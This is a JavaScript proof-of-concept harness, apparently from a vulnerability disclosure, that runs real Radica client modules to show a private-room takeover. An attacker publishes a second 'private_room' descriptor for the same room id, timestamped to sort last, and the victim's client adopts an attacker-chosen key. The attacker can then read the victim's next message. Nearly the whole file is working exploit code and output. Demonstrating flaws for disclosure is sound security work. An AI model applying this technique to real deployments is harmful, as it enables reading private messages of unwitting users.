// FDA-R-07 oracle: private-room takeover via a self-declared `private_room` descriptor.
//
// Runs the REAL vulnerable Radica client modules vendored in this directory (Radica @ 1f02a0d1,
// MIT) against deterministic test keys:
//   - shared/roomFold.js          foldRoom()
//   - ui/src/privateRooms.ts      PrivateRoomManager (mergeFoldedRoom + getPrivateRoomKey)
//   - ui/src/crypto.ts            encryptRoomKeyForPeer / decryptRoomKeyFromPeer / symmetric helpers
//
// It builds an honest creator descriptor and an attacker descriptor for the same room id,
// shows foldRoom accepts the attacker's descriptor (last ts wins, creator === entry.author),
// that the victim's client adopts the attacker-sealed room key, and that the attacker can read
// the victim's next message. The Rust engine publishes the returned entries to a real
// radica_log.wasm room/<id> log and records the node acceptance separately.
//
// Input (env LOOPHOLE_ORACLE_INPUT): {"now": <unix ms>, "unique": "<run suffix>"}
// Output: one JSON object on stdout (no other output).

import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { foldRoom } from "../shared/roomFold.js";
import { PrivateRoomManager } from "../ui/src/privateRooms.ts";
import {
  encryptRoomKeyForPeer,
  encryptWithSymmetricKey,
  decryptWithSymmetricKey,
} from "../ui/src/crypto.ts";
import { blake3 } from "../ui/node_modules/@noble/hashes/blake3.js";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const CLIENT_ROOT = path.resolve(HERE, "..");
const REPO_ROOT = path.resolve(CLIENT_ROOT, "..", "..");
const input = JSON.parse(process.env.LOOPHOLE_ORACLE_INPUT || "{}");
const now = Number.isFinite(Number(input.now)) ? Number(input.now) : Date.now();
const unique = String(input.unique || crypto.randomBytes(4).toString("hex"));

const APP = "/v1/contract/web/Ex88TLL48HQPA6CuYQuhc2zKFjcEdUeHbreNBrfVL2Sw/";
const MAX_SKEW_MS = 10 * 60 * 1000;
const POW_BITS = 12;

const hex = (b) => Buffer.from(b).toString("hex");
const sha256hex = (data) => crypto.createHash("sha256").update(data).digest("hex");
const blake3hex = (data) => hex(blake3(typeof data === "string" ? Buffer.from(data, "utf8") : data));

const PKCS8 = Buffer.from("302e020100300506032b657004220420", "hex");
function keypair(seed) {
  const seedBytes = new Uint8Array(seed);
  const priv = crypto.createPrivateKey({ key: Buffer.concat([PKCS8, Buffer.from(seedBytes)]), format: "der", type: "pkcs8" });
  const pub = crypto.createPublicKey(priv).export({ format: "der", type: "spki" }).subarray(-32);
  return {
    pkHex: hex(pub),
    seed: seedBytes,
    sign(msg) {
      return crypto.sign(null, Buffer.from(msg, "utf8"), priv).toString("hex");
    },
  };
}

export const lp = (tag, fields) => `${tag}|` + fields.map((f) => `${Buffer.byteLength(String(f), "utf8")}:${f}`).join("");
const stateSlot = (type, subject = "") => `${type}:${sha256hex(`${type}|${String(subject ?? "")}`).slice(0, 24)}`;
const logParams = (logName, app = APP) => `radica/${logName}|${app}`;
const logParamsHex = (logName, app = APP) => hex(Buffer.from(logParams(logName, app), "utf8"));
const entryMsg2 = (logName, app, author, id, ts, bodyHashHex, nonce) =>
  lp("radica/log/v2", [logParamsHex(logName, app), author, id, ts, bodyHashHex, nonce]);
function powBits(msg) {
  let n = 0;
  for (const b of blake3(Buffer.from(msg, "utf8"))) {
    n += Math.clz32(b) - 24;
    if (b !== 0) break;
  }
  return n;
}
function makeLogEntryV2(kp, logName, bodyObj, ts, opts = {}) {
  const author = kp.pkHex;
  const id = opts.id ?? stateSlot(bodyObj.type ?? opts.type ?? "x", opts.subject ?? "");
  const body = JSON.stringify(bodyObj);
  const bodyHash = blake3hex(body);
  const msgOf = (nonce) => entryMsg2(logName, APP, author, id, ts, bodyHash, nonce);
  let nonce = 0;
  while (powBits(msgOf(nonce)) < POW_BITS) nonce++;
  const sig = kp.sign(msgOf(nonce));
  return { author, id, ts, body, sig, v: 2, nonce };
}

// Deterministic test keys (same seeds as the original repro).
const C = keypair(Buffer.alloc(32, 0x91)); // room creator
const M = keypair(Buffer.alloc(32, 0x92)); // victim member
const X = keypair(Buffer.alloc(32, 0x93)); // attacker
const identityM = { pubkey: M.pkHex, secretKey: M.seed, encPub: M.pkHex };
const identityX = { pubkey: X.pkHex, secretKey: X.seed, encPub: X.pkHex };

const roomId = `privroom_${unique}_${"cd".repeat(8)}`;
const roomLog = `room/${roomId}`;
const inboxLog = `inbox/${M.pkHex}`;
const realKey = new Uint8Array(Buffer.alloc(32, 0x55)); // honest room key
const attackerKey = new Uint8Array(Buffer.alloc(32, 0xaa)); // key only the attacker knows

// Honest creator descriptor: real key sealed to creator and member by the creator.
const creatorCopyM = await encryptRoomKeyForPeer(C.seed, M.pkHex, realKey);
const creatorCopyC = await encryptRoomKeyForPeer(C.seed, C.pkHex, realKey);
const creatorRoom = {
  id: roomId,
  name_encrypted: "sym:honest",
  creator: C.pkHex,
  createdAt: now - 100_000,
  members: [C.pkHex, M.pkHex],
  moderators: [],
  encrypted_keys: { [C.pkHex]: creatorCopyC, [M.pkHex]: creatorCopyM },
  creator_enc_pub: C.pkHex,
  keys_enc_pub: C.pkHex,
  is_channel: false,
};
const creatorEntry = makeLogEntryV2(C, roomLog, { type: "private_room", room: creatorRoom }, now - 100_000);

// Attacker descriptor: same room id, creator = attacker, fresh key sealed by the attacker to
// the victim. ts within MAX_SKEW_MS so the log-contract update accepts it and it sorts last.
const attackerCopyM = await encryptRoomKeyForPeer(identityX.secretKey, M.pkHex, attackerKey);
const attackerCopyX = await encryptRoomKeyForPeer(identityX.secretKey, X.pkHex, attackerKey);
const attackerRoom = {
  id: roomId,
  name_encrypted: "sym:attacker-renamed",
  creator: X.pkHex,
  createdAt: now - 50_000,
  members: [X.pkHex, M.pkHex],
  moderators: [X.pkHex],
  encrypted_keys: { [X.pkHex]: attackerCopyX, [M.pkHex]: attackerCopyM },
  creator_enc_pub: X.pkHex,
  keys_enc_pub: X.pkHex,
  is_channel: false,
};
const attackerTs = now + Math.floor(MAX_SKEW_MS * 0.9);
const attackerEntry = makeLogEntryV2(X, roomLog, { type: "private_room", room: attackerRoom }, attackerTs);

// Room id leak: a room_invite lives in the victim's public inbox/<pk> log.
const inviteEntry = makeLogEntryV2(C, inboxLog, { type: "room_invite", room: creatorRoom }, now - 90_000);

// 1) real fold: honest state vs honest + attacker descriptor
const foldHonest = foldRoom([creatorEntry], roomId);
const foldTaken = foldRoom([creatorEntry, attackerEntry], roomId);

// 2) real client manager: fold result -> stored room -> getPrivateRoomKey
const storageMap = new Map();
const storage = {
  getItem: (k) => storageMap.get(k) ?? null,
  setItem: (k, v) => storageMap.set(k, v),
  removeItem: (k) => storageMap.delete(k),
};
const deps = {
  storage,
  flushStorage: () => {},
  logEntries: () => [],
  logAppend: async () => {},
  refreshLog: async () => {},
  logOfRoom: () => roomLog,
  nodeGet: async () => null,
  nodePut: async () => {},
  readKeysReady: async () => {},
  encPubOf: async (pk) => pk,
  isConnected: () => false,
  me: () => M.pkHex,
  visibleChat: () => [],
  computeLogJoins: () => [],
  plain: async (_k, fn) => fn(),
  broadcast: () => {},
  addNotification: () => {},
  notifyListeners: () => {},
  now: () => now,
};
const manager = new PrivateRoomManager(deps);
manager.mergeFoldedRoom(roomId, foldHonest);
const beforeRoom = manager.readRooms().find((r) => r.id === roomId);
const keyBefore = await manager.getPrivateRoomKey(identityM, beforeRoom);
manager.mergeFoldedRoom(roomId, foldTaken);
const afterRoom = manager.readRooms().find((r) => r.id === roomId);
const keyAfter = await manager.getPrivateRoomKey(identityM, afterRoom);
manager.dispose();

const adoptedKeyMatches = !!keyAfter && hex(keyAfter) === hex(attackerKey);
const keptHonestKey = !!keyAfter && hex(keyAfter) === hex(realKey);

// 3) confidentiality: victim's next message is encrypted under the adopted (attacker) key.
let leak = null;
if (keyAfter) {
  const plaintext = "meet at the usual place, 9pm";
  const cipher = await encryptWithSymmetricKey(keyAfter, plaintext);
  const attackerPlain = await decryptWithSymmetricKey(attackerKey, cipher);
  leak = { plaintext, ciphertext_prefix: cipher.slice(0, 40) + "...", attacker_decrypts: attackerPlain };
}

const moduleFiles = [
  "shared/roomFold.js",
  "ui/src/privateRooms.ts",
  "ui/src/crypto.ts",
  "ui/src/logfold.ts",
  "ui/src/nativeRooms.ts",
  "ui/src/freenet.ts",
];
const modules = {};
for (const rel of moduleFiles) {
  const p = path.join(CLIENT_ROOT, rel);
  if (fs.existsSync(p)) modules[rel] = sha256hex(fs.readFileSync(p));
}
const pkg = (name) => {
  try {
    return JSON.parse(fs.readFileSync(path.join(CLIENT_ROOT, "ui/node_modules/@noble", name, "package.json"), "utf8")).version;
  } catch {
    return null;
  }
};

const verdict = {
  attacker_is_creator_in_fold: foldTaken.creator === X.pkHex,
  honest_creator_in_fold: foldHonest.creator === C.pkHex,
  victim_key_before_is_honest: !!keyBefore && hex(keyBefore) === hex(realKey),
  victim_adopted_attacker_key: adoptedKeyMatches,
  victim_kept_honest_key: keptHonestKey,
  attacker_reads_future_message: leak?.attacker_decrypts === "meet at the usual place, 9pm",
  all_pass: false,
};
verdict.all_pass =
  verdict.attacker_is_creator_in_fold &&
  verdict.honest_creator_in_fold &&
  verdict.victim_key_before_is_honest &&
  verdict.victim_adopted_attacker_key &&
  !verdict.victim_kept_honest_key &&
  verdict.attacker_reads_future_message;

const out = {
  oracle: "room_takeover",
  source: {
    repo: "https://github.com/scobru/radica",
    commit: "1f02a0d1",
    license: "MIT",
    client_root: "assets/radica-client",
  },
  modules,
  noble: { hashes: pkg("hashes"), curves: pkg("curves"), ed25519: pkg("ed25519") },
  now,
  unique,
  roomId,
  roomLog,
  inboxLog,
  keys: { creator: C.pkHex, victim: M.pkHex, attacker: X.pkHex },
  entries: { creator: creatorEntry, attacker: attackerEntry, invite: inviteEntry },
  params: {
    room_hex: logParamsHex(roomLog),
    room_utf8: logParams(roomLog),
    inbox_hex: logParamsHex(inboxLog),
    inbox_utf8: logParams(inboxLog),
    app: APP,
  },
  setup: {
    attacker_entry_ts: attackerTs,
    attacker_ts_within_skew: attackerTs <= now + MAX_SKEW_MS,
    honest_key_hex: hex(realKey),
    attacker_key_hex: hex(attackerKey),
    honest_creator: C.pkHex,
    victim: M.pkHex,
    attacker: X.pkHex,
  },
  fold: {
    honest: {
      creator: foldHonest.creator,
      members: foldHonest.members,
      keys_enc_pub: foldHonest.keys_enc_pub,
    },
    after_attacker_descriptor: {
      creator: foldTaken.creator,
      members: foldTaken.members,
      moderators: foldTaken.moderators,
      keys_enc_pub: foldTaken.keys_enc_pub,
      attacker_won: foldTaken.creator === X.pkHex,
    },
  },
  client: {
    stored_room_before: {
      creator: beforeRoom.creator,
      keys_enc_pub: beforeRoom.keys_enc_pub,
    },
    victim_key_before: keyBefore ? hex(keyBefore) : null,
    stored_room_after: {
      creator: afterRoom.creator,
      keys_enc_pub: afterRoom.keys_enc_pub,
    },
    victim_key_after: keyAfter ? hex(keyAfter) : null,
    victim_adopted_attacker_key: adoptedKeyMatches,
    note: "getPrivateRoomKey opens encrypted_keys[me] with keys_enc_pub first; mergeFoldedRoom stores the fold's creator/keys for native rooms.",
  },
  confidentiality: {
    victim_encrypts_with_adopted_key: adoptedKeyMatches,
    attacker_knows_key: hex(attackerKey),
    leaked_message: leak,
    attacker_can_read_future_messages: verdict.attacker_reads_future_message,
  },
  verdict,
};
console.log(JSON.stringify(out));
